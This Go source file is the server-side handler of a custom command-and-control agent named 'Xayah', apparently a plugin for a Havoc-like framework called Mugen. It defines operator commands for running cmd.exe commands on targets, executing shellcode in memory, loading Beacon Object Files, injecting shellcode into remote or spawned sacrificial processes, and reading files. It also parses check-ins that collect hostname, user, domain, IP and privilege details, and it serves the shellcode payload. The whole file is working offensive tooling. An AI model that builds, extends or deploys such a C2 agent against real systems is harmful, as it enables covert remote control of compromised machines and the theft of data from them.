package main

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"

	"xayah-handler/internal/logger"
	"xayah-handler/internal/mugen"
	"xayah-handler/internal/protocol"
)

// -------------------------------------------------------------------- //
// Constants                                                             //
// -------------------------------------------------------------------- //

const (
	xayahName    = "Xayah"
	xayahVersion = "1.0"
	xayahAuthor  = "Xayah"
	// MagicValue 'XAYA' = 0x58415941
	xayahMagicStr = "0x58415941"
)

// -------------------------------------------------------------------- //
// Agent definition                                                      //
// -------------------------------------------------------------------- //

// newXayahAgent builds the complete AgentDef for Mugen.
func newXayahAgent(svc *mugen.Client) *mugen.AgentDef {
	return &mugen.AgentDef{
		Name:        xayahName,
		Description: "Windows x64 shellcode agent: Xayah protocol",
		Version:     xayahVersion,
		Author:      xayahAuthor,
		MagicValue:  xayahMagicStr,
		Arch:        []string{"x64"},
		Formats: []mugen.AgentFormat{
			{Name: "Windows Shellcode", Extension: ".bin"},
		},
		BuildingConfig: map[string]any{
			"C2 Host":        "127.0.0.1",
			"C2 Port":        "8080",
			"Sleep (ms)":     "5000",
			"HTTPS":          false,
			"URI":            "/xayah",
			"shellcode_path": "",
		},
		Commands: xayahCommands(),
		Response: xayahResponse,
		Generate: xayahGenerate,
	}
}

// -------------------------------------------------------------------- //
// Commands                                                              //
// -------------------------------------------------------------------- //

func xayahCommands() []mugen.AgentCommand {
	return []mugen.AgentCommand{
		{
			CommandId:   int(protocol.CmdCheckin),
			Name:        "checkin",
			Description: "Request the agent to resend its metadata",
			NeedAdmin:   false,
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				pk := protocol.NewPacker(4)
				pk.AddU32LE(protocol.CmdCheckin)
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] checkin requested", id)
				}
				return pk.Bytes(), nil
			},
		},
		{
			CommandId:   int(protocol.CmdSleep),
			Name:        "sleep",
			Description: "Update the agent polling interval (ms)",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "ms", IsFilePath: false, IsOptional: false},
				{Name: "jitter", IsFilePath: false, IsOptional: true},
			},
			Help: "Usage: sleep <ms>  (not Demon sleep/jitter — ms only, min 100)",
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				msStr, ok := args["ms"].(string)
				if !ok || strings.TrimSpace(msStr) == "" {
					return nil, fmt.Errorf("sleep: missing ms (example: sleep 5000)")
				}
				var ms uint32
				if _, err := fmt.Sscanf(strings.Fields(msStr)[0], "%d", &ms); err != nil {
					return nil, fmt.Errorf("sleep: invalid ms %q (example: sleep 5000)", msStr)
				}
				if ms < 100 || ms > 3_600_000 {
					return nil, fmt.Errorf("sleep: ms must be 100–3600000 (got %d); not Demon-style sleep 0 0", ms)
				}
				return protocol.BuildSleep(ms), nil
			},
		},
		{
			CommandId:   int(protocol.CmdShellEx),
			Name:        "shellex",
			Description: "Execute shellcode in-memory inside the current process",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "Shellcode Path", IsFilePath: true, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				val, ok := args["Shellcode Path"].(string)
				if !ok {
					return nil, fmt.Errorf("shellex: missing shellcode path")
				}
				sc, err := base64.StdEncoding.DecodeString(val)
				if err != nil {
					return nil, fmt.Errorf("shellex: base64 decode: %w", err)
				}
				if len(sc) == 0 {
					return nil, fmt.Errorf("shellex: empty shellcode")
				}
				if len(sc) > protocol.MaxMsgSize {
					return nil, fmt.Errorf("shellex: shellcode too large (%d bytes)", len(sc))
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] shellex: %d bytes", id, len(sc))
				}
				return protocol.BuildShellEx(sc), nil
			},
		},
		{
			CommandId:   int(protocol.CmdShell),
			Name:        "shell",
			Description: "Execute a shell command on the target (cmd.exe /c) and return output",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "cmd", IsFilePath: false, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				cmd, ok := args["cmd"].(string)
				if !ok || cmd == "" {
					return nil, fmt.Errorf("shell: missing cmd parameter")
				}
				if len(cmd) > 8192 {
					return nil, fmt.Errorf("shell: command too long (%d bytes)", len(cmd))
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] shell: %q", id, cmd)
				}
				return protocol.BuildShell(cmd), nil
			},
		},
		{
			CommandId:   int(protocol.CmdInlineExecute),
			Name:        "inline-execute",
			Description: "Execute a Beacon Object File (COFF/BOF) in the current process",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "Path", IsFilePath: true, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				obj, src, err := resolveObjectFile(args)
				if err != nil {
					return nil, fmt.Errorf("inline-execute: %w", err)
				}
				if len(obj) > protocol.MaxMsgSize {
					return nil, fmt.Errorf("inline-execute: object too large (%d bytes)", len(obj))
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] inline-execute: %d bytes (from %s)", id, len(obj), src)
				}
				return protocol.BuildInlineExecute(obj), nil
			},
		},
		{
			CommandId:   int(protocol.CmdShellcodeLoad),
			Name:        "shellcode-load",
			Description: "Load a shellcode inject technique (PIC bin). Builtin inject is used if none loaded.",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "technique", IsFilePath: false, IsOptional: false},
				{Name: "format", IsFilePath: false, IsOptional: false},
				{Name: "path", IsFilePath: true, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				techStr, _ := args["technique"].(string)
				fmtStr, _ := args["format"].(string)
				var tech, format uint32
				switch strings.ToLower(strings.TrimSpace(techStr)) {
				case "inject":
					tech = protocol.ScTechInject
				case "spawn":
					tech = protocol.ScTechSpawn
				default:
					return nil, fmt.Errorf("shellcode-load: technique must be inject or spawn")
				}
				switch strings.ToLower(strings.TrimSpace(fmtStr)) {
				case "bin":
					format = protocol.ScFmtBin
				case "coff":
					format = protocol.ScFmtCoff
				default:
					return nil, fmt.Errorf("shellcode-load: format must be bin or coff")
				}
				bin, src, err := resolveBinaryFile(args, "path")
				if err != nil {
					return nil, fmt.Errorf("shellcode-load: %w", err)
				}
				if len(bin) == 0 {
					return nil, fmt.Errorf("shellcode-load: empty binary")
				}
				if len(bin) > protocol.MaxMsgSize {
					return nil, fmt.Errorf("shellcode-load: binary too large (%d bytes)", len(bin))
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] shellcode-load: tech=%s fmt=%s %d bytes (%s)",
						id, techStr, fmtStr, len(bin), src)
				}
				return protocol.BuildShellcodeLoad(tech, format, bin), nil
			},
		},
		{
			CommandId:   int(protocol.CmdShellcodeInject),
			Name:        "shellcode-inject",
			Description: "Inject shellcode into a remote process (loaded technique or builtin)",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "Pid", IsFilePath: false, IsOptional: false},
				{Name: "Arch", IsFilePath: false, IsOptional: false},
				{Name: "Shellcode Path", IsFilePath: true, IsOptional: false},
				{Name: "Argument", IsFilePath: false, IsOptional: true},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				pidStr, _ := args["Pid"].(string)
				archStr, _ := args["Arch"].(string)
				pid64, err := strconv.ParseUint(strings.TrimSpace(pidStr), 10, 32)
				if err != nil {
					return nil, fmt.Errorf("shellcode-inject: bad Pid: %w", err)
				}
				var arch uint32
				switch strings.ToLower(strings.TrimSpace(archStr)) {
				case "x64", "amd64", "64":
					arch = protocol.ScArchX64
				case "x86", "i386", "32":
					arch = protocol.ScArchX86
				default:
					return nil, fmt.Errorf("shellcode-inject: Arch must be x64 or x86")
				}
				sc, src, err := resolveBinaryFile(args, "Shellcode Path")
				if err != nil {
					return nil, fmt.Errorf("shellcode-inject: %w", err)
				}
				if len(sc) == 0 {
					return nil, fmt.Errorf("shellcode-inject: empty shellcode")
				}
				if len(sc) > protocol.MaxMsgSize {
					return nil, fmt.Errorf("shellcode-inject: shellcode too large (%d bytes)", len(sc))
				}
				var argv []byte
				if a, ok := args["Argument"].(string); ok && a != "" {
					if dec, err := base64.StdEncoding.DecodeString(a); err == nil {
						argv = dec
					} else {
						argv = []byte(a)
					}
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] shellcode-inject: pid=%d arch=%s %d bytes (%s)",
						id, pid64, archStr, len(sc), src)
				}
				return protocol.BuildShellcodeInject(uint32(pid64), arch, sc, 0, argv, 0), nil
			},
		},
		{
			CommandId:   int(protocol.CmdShellcodeSpawn),
			Name:        "shellcode-spawn",
			Description: "Spawn a sacrificial process and inject shellcode (loaded spawn technique or builtin)",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "Arch", IsFilePath: false, IsOptional: false},
				{Name: "SpawnTo", IsFilePath: false, IsOptional: true},
				{Name: "Shellcode Path", IsFilePath: true, IsOptional: false},
				{Name: "Argument", IsFilePath: false, IsOptional: true},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				archStr, _ := args["Arch"].(string)
				spawnTo, _ := args["SpawnTo"].(string)
				var arch uint32
				switch strings.ToLower(strings.TrimSpace(archStr)) {
				case "x64", "amd64", "64":
					arch = protocol.ScArchX64
				case "x86", "i386", "32":
					arch = protocol.ScArchX86
				default:
					return nil, fmt.Errorf("shellcode-spawn: Arch must be x64 or x86")
				}
				sc, src, err := resolveBinaryFile(args, "Shellcode Path")
				if err != nil {
					return nil, fmt.Errorf("shellcode-spawn: %w", err)
				}
				if len(sc) == 0 {
					return nil, fmt.Errorf("shellcode-spawn: empty shellcode")
				}
				if len(sc) > protocol.MaxMsgSize {
					return nil, fmt.Errorf("shellcode-spawn: shellcode too large (%d bytes)", len(sc))
				}
				var argv []byte
				if a, ok := args["Argument"].(string); ok && a != "" {
					if dec, err := base64.StdEncoding.DecodeString(a); err == nil {
						argv = dec
					} else {
						argv = []byte(a)
					}
				}
				if id, ok := args["DemonID"].(string); ok {
					logger.Info("[%s] shellcode-spawn: arch=%s spawnTo=%q %d bytes (%s)",
						id, archStr, spawnTo, len(sc), src)
				}
				return protocol.BuildShellcodeSpawn(arch, strings.TrimSpace(spawnTo), sc, 0, argv, 0), nil
			},
		},
		{
			CommandId:   int(protocol.CmdPwd),
			Name:        "pwd",
			Description: "Print current working directory",
			NeedAdmin:   false,
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				return protocol.BuildPwd(), nil
			},
		},
		{
			CommandId:   int(protocol.CmdCd),
			Name:        "cd",
			Description: "Change working directory",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "path", IsFilePath: false, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				path, _ := args["path"].(string)
				if strings.TrimSpace(path) == "" {
					return nil, fmt.Errorf("cd: missing path")
				}
				return protocol.BuildCd(path), nil
			},
		},
		{
			CommandId:   int(protocol.CmdLs),
			Name:        "ls",
			Description: "List directory entries",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "path", IsFilePath: false, IsOptional: true},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				path, _ := args["path"].(string)
				return protocol.BuildLs(strings.TrimSpace(path)), nil
			},
		},
		{
			CommandId:   int(protocol.CmdCat),
			Name:        "cat",
			Description: "Read a file (max 512 KiB)",
			NeedAdmin:   false,
			Params: []mugen.AgentCommandParam{
				{Name: "path", IsFilePath: false, IsOptional: false},
			},
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				path, _ := args["path"].(string)
				if strings.TrimSpace(path) == "" {
					return nil, fmt.Errorf("cat: missing path")
				}
				return protocol.BuildCat(strings.TrimSpace(path)), nil
			},
		},
		{
			CommandId:   int(protocol.CmdExit),
			Name:        "exit",
			Description: "Cleanly terminate the agent",
			NeedAdmin:   false,
			JobGenerate: func(agent *mugen.AgentDef, args map[string]any) ([]byte, error) {
				pk := protocol.NewPacker(4)
				pk.AddU32LE(protocol.CmdExit)
				return pk.Bytes(), nil
			},
		},
	}
}

// -------------------------------------------------------------------- //
// xayahResponse: handle HTTP packets from the agent                   //
// -------------------------------------------------------------------- //

func xayahResponse(svc *mugen.Client, body map[string]any) []byte {

	/*
	 * Mugen pre-parses the header before forwarding to us.
	 * body["AgentHeader"] already contains Size, MagicValue, AgentID (strings).
	 * body["Response"]    = base64([4B CmdID BE][...payload...])
	 *                       <- everything AFTER the first 12 bytes
	 */

	agentHeader, hasHeader := body["AgentHeader"]
	if !hasHeader {
		logger.Error("xayahResponse: missing AgentHeader")
		return nil
	}

	// ── Validate MagicValue from AgentHeader ─────────────────────────────
	headerMap, _ := agentHeader.(map[string]any)
	magicStr, _ := headerMap["MagicValue"].(string)
	magicVal, parseErr := strconv.ParseUint(strings.TrimPrefix(magicStr, "0x"), 16, 32)
	if parseErr != nil || uint32(magicVal) != protocol.MagicValue {
		logger.Error("xayahResponse: invalid magic %q (expected %08x)", magicStr, protocol.MagicValue)
		return nil
	}

	agentIDStr_hdr, _ := headerMap["AgentID"].(string)
	logger.Debug("xayahResponse: magic=0x%08x agentID_hdr=%s", magicVal, agentIDStr_hdr)

	// ── Decode body["Response"] ──────────────────────────────────────────
	rawB64, ok := body["Response"].(string)
	if !ok {
		logger.Error("xayahResponse: missing Response field")
		return nil
	}
	raw, err := base64.StdEncoding.DecodeString(rawB64)
	if err != nil {
		logger.Error("xayahResponse: base64 decode: %v", err)
		return nil
	}
	if len(raw) > protocol.MaxMsgSize {
		logger.Error("xayahResponse: packet too large (%d)", len(raw))
		return nil
	}

	logger.Debug("xayahResponse payload (%d bytes):\n%s", len(raw), hex.Dump(raw))

	// body["Response"] starts directly at CommandID (Mugen has already consumed
	// payload_size + MagicValue + AgentID from the raw HTTP body).
	p := protocol.NewParser(raw)
	if p.Remain() < 4 {
		logger.Error("xayahResponse: packet too short (%d bytes)", len(raw))
		return nil
	}

	// 1. CommandID: first field in Header.Data
	cmdID, err := p.ReadU32()
	if err != nil {
		logger.Error("xayahResponse: cmdID: %v", err)
		return nil
	}
	// p is now positioned at the command-specific payload

	agentInfo, agentPresent := body["Agent"].(map[string]any)
	if !agentPresent || agentInfo == nil {
		agentInfo = nil
	}
	agentIDStr, _ := agentInfo["NameID"].(string)

	logger.Debug("xayahResponse: cmdID=0x%x agentPresent=%v", cmdID, agentInfo != nil)

	if agentInfo == nil && cmdID != protocol.CmdCheckin {
		logger.Error("xayahResponse: unregistered agent, cmd 0x%x rejected", cmdID)
		return nil
	}

	// ================================================================ //
	// Agent registered (or check-in in progress)                          //
	// ================================================================ //

	switch cmdID {

	case protocol.CmdCheckin:
		info, err := protocol.ParseCheckin(p)
		if err != nil {
			logger.Error("xayahResponse: parseCheckin: %v", err)
			return nil
		}
		if agentInfo == nil {
			logger.Info("[NEW AGENT] id=0x%08x host=%s user=%s domain=%s ip=%s proc=%s pid=%d arch=%s elevated=%v os=%s",
				info.AgentID, info.Hostname, info.Username, info.Domain,
				info.IPAddr, info.ProcessName(), info.PID,
				info.ProcessArch(), info.IsElevated(), info.OSVersion())
		} else {
			logger.Info("[%s] check-in -> notify Mugen UI (refresh session)", fmt.Sprintf("%08x", info.AgentID))
		}

		osVersionDot := fmt.Sprintf("%d.%d.%d.%d.%d",
			info.OSMajor, info.OSMinor, 0, 0, info.OSBuild)

		regInfo := map[string]any{
			"AgentID":          fmt.Sprintf("%08x", info.AgentID),
			"Hostname":         info.Hostname,
			"Username":         info.Username,
			"Domain":           info.Domain,
			"InternalIP":       info.IPAddr,
			"Process Path":     info.ProcPath,
			"Process Name":     info.ProcessName(),
			"Process ID":       fmt.Sprintf("%d", info.PID),
			"Process Arch":     info.ProcessArch(),
			"Process Elevated": fmt.Sprintf("%v", info.IsElevated()),
			"OS Version":       osVersionDot,
			"OS Build":         fmt.Sprintf("%d", info.OSBuild),
			"Sleep":            "5000",
		}
		if err := svc.RegisterAgent(agentHeader, regInfo); err != nil {
			logger.Error("xayahResponse: RegisterAgent: %v", err)
			return nil
		}

		resp := make([]byte, 4)
		binary.LittleEndian.PutUint32(resp, info.AgentID)
		return resp

	case protocol.CmdOutput:
		out, err := protocol.ParseOutput(p)
		if err != nil {
			logger.Error("[%s] output: %s", agentIDStr, err)
			return nil
		}
		msgType := mugen.MsgGood
		switch out.Type {
		case protocol.CbError:
			msgType = mugen.MsgError
		case protocol.CbInfo:
			msgType = mugen.MsgInfo
		}
		_ = svc.ConsoleWrite(agentIDStr, msgType, "output:", out.Text)

	case protocol.CmdTaskGet:
		tasks, err := svc.GetTaskQueue(agentInfo)
		if err != nil {
			logger.Error("[%s] getTaskQueue: %s", agentIDStr, err)
			return protocol.BuildNop()
		}
		if len(tasks) == 0 {
			return protocol.BuildNop()
		}
		logger.Info("[%s] sending tasks (%d bytes)", agentIDStr, len(tasks))
		return tasks

	default:
		logger.Error("[%s] unknown cmdID 0x%x: ignored", agentIDStr, cmdID)
	}

	return nil
}

// -------------------------------------------------------------------- //
// xayahGenerate: send compiled shellcode to the operator              //
// -------------------------------------------------------------------- //

func xayahGenerate(svc *mugen.Client, body map[string]any) {
	clientID, _ := body["ClientID"].(string)
	if clientID == "" {
		logger.Error("xayahGenerate: missing ClientID")
		return
	}

	config, _ := body["BuildConfig"].(map[string]any)
	binPath := resolveBinPath(config)

	_ = svc.BuilderLog(clientID, mugen.MsgInfo, "Loading shellcode: "+binPath)

	shellcode, err := os.ReadFile(binPath)
	if err != nil {
		msg := fmt.Sprintf("Could not read shellcode: %v", err)
		logger.Error("xayahGenerate: %s", msg)
		_ = svc.BuilderLog(clientID, mugen.MsgError, msg)
		return
	}
	if len(shellcode) == 0 {
		_ = svc.BuilderLog(clientID, mugen.MsgError, "Empty shellcode")
		return
	}

	_ = svc.BuilderLog(clientID, mugen.MsgGood,
		fmt.Sprintf("Shellcode ready: %d bytes", len(shellcode)))

	if err := svc.BuilderPayload(clientID, "Xayah.x64.bin", shellcode); err != nil {
		logger.Error("xayahGenerate: BuilderPayload: %v", err)
	}
}

// resolveObjectFile loads a BOF/COFF from Mugen args.
// Accepts either:
//   - base64 file contents (GUI file picker with IsFilePath)
//   - absolute/relative filesystem path (CLI: inline-execute /path/to/file.o)
func resolveObjectFile(args map[string]any) (data []byte, source string, err error) {
	keys := []string{"Path", "path", "BOF Path", "Object Path", "File", "file"}
	var val string
	var usedKey string

	for _, k := range keys {
		if v, ok := args[k].(string); ok && strings.TrimSpace(v) != "" {
			val = v
			usedKey = k
			break
		}
	}

	// Fallback: any string arg that looks like a .o/.obj path
	if val == "" {
		for k, raw := range args {
			if k == "Command" || k == "DemonID" || k == "AgentID" {
				continue
			}
			s, ok := raw.(string)
			if !ok || s == "" {
				continue
			}
			low := strings.ToLower(s)
			if strings.HasSuffix(low, ".o") || strings.HasSuffix(low, ".obj") ||
				strings.Contains(s, "/") || strings.Contains(s, "\\") {
				val = s
				usedKey = k
				break
			}
		}
	}

	if val == "" {
		argKeys := make([]string, 0, len(args))
		for k := range args {
			argKeys = append(argKeys, k)
		}
		return nil, "", fmt.Errorf("missing Path (args keys: %v)", argKeys)
	}

	// 1) GUI path: value is base64 of file bytes
	if decoded, decErr := base64.StdEncoding.DecodeString(val); decErr == nil && len(decoded) > 0 {
		// COFF x64 machine type 0x8664, or at least non-trivial binary
		if len(decoded) >= 2 {
			magic := binary.LittleEndian.Uint16(decoded[:2])
			if magic == 0x8664 || magic == 0x14c {
				return decoded, "base64:"+usedKey, nil
			}
		}
		// If it does not look like a filesystem path, accept raw decode
		if !strings.Contains(val, "/") && !strings.Contains(val, "\\") && !strings.Contains(val, ".") {
			return decoded, "base64:"+usedKey, nil
		}
	}

	// 2) CLI path: value is a path on the handler/operator machine
	path := val
	if decoded, decErr := base64.StdEncoding.DecodeString(val); decErr == nil {
		// Sometimes the path string itself is base64-encoded
		if p := string(decoded); strings.Contains(p, "/") || strings.Contains(p, "\\") ||
			strings.HasSuffix(strings.ToLower(p), ".o") {
			path = p
		}
	}

	data, readErr := os.ReadFile(path)
	if readErr != nil {
		return nil, "", fmt.Errorf("read %q: %w (key=%s)", path, readErr, usedKey)
	}
	if len(data) == 0 {
		return nil, "", fmt.Errorf("empty file %q", path)
	}
	return data, "file:"+path, nil
}

// resolveBinaryFile loads raw bytes from Mugen args (base64 or filesystem path).
func resolveBinaryFile(args map[string]any, preferredKey string) (data []byte, source string, err error) {
	keys := []string{preferredKey, "path", "Path", "Shellcode Path", "File", "file"}
	var val string
	var usedKey string

	for _, k := range keys {
		if k == "" {
			continue
		}
		if v, ok := args[k].(string); ok && strings.TrimSpace(v) != "" {
			val = v
			usedKey = k
			break
		}
	}
	if val == "" {
		return nil, "", fmt.Errorf("missing binary path/data")
	}

	if decoded, decErr := base64.StdEncoding.DecodeString(val); decErr == nil && len(decoded) > 0 {
		// Prefer filesystem path when the decoded string looks like one
		if p := string(decoded); (strings.Contains(p, "/") || strings.Contains(p, "\\")) &&
			!strings.ContainsAny(p, "\x00") && len(p) < 512 {
			if raw, readErr := os.ReadFile(p); readErr == nil && len(raw) > 0 {
				return raw, "file:"+p, nil
			}
		}
		// Otherwise treat as raw file contents (GUI IsFilePath)
		if !strings.Contains(val, "/") && !strings.Contains(val, "\\") {
			return decoded, "base64:"+usedKey, nil
		}
	}

	path := val
	data, readErr := os.ReadFile(path)
	if readErr != nil {
		return nil, "", fmt.Errorf("read %q: %w (key=%s)", path, readErr, usedKey)
	}
	if len(data) == 0 {
		return nil, "", fmt.Errorf("empty file %q", path)
	}
	return data, "file:" + path, nil
}

// resolveBinPath locates the compiled shellcode binary.
func resolveBinPath(config map[string]any) string {
	if config != nil {
		if p, ok := config["shellcode_path"].(string); ok && p != "" {
			return p
		}
	}
	exe, _ := os.Executable()
	base := filepath.Dir(exe)

	// Absolute path of the current working directory (e.g. go run ./cmd)
	cwd, _ := os.Getwd()

	candidates := []string{
		// From the current directory (e.g. launched from handler/) -> ../agent/Bin/
		filepath.Join(cwd, "..", "agent", "Bin", "Xayah.x64.bin"),
		// From the current directory (e.g. launched from Xayah/) -> agent/Bin/
		filepath.Join(cwd, "agent", "Bin", "Xayah.x64.bin"),
		// From the compiled executable directory
		filepath.Join(base, "..", "agent", "Bin", "Xayah.x64.bin"),
		filepath.Join(base, "agent", "Bin", "Xayah.x64.bin"),
	}
	for _, c := range candidates {
		if _, err := os.Stat(c); err == nil {
			return c
		}
	}
	return candidates[len(candidates)-1]
}

// processName extracts the executable name from a Windows path.
func processName(path string) string {
	path = strings.ReplaceAll(path, "\\", "/")
	parts := strings.Split(path, "/")
	return parts[len(parts)-1]
}
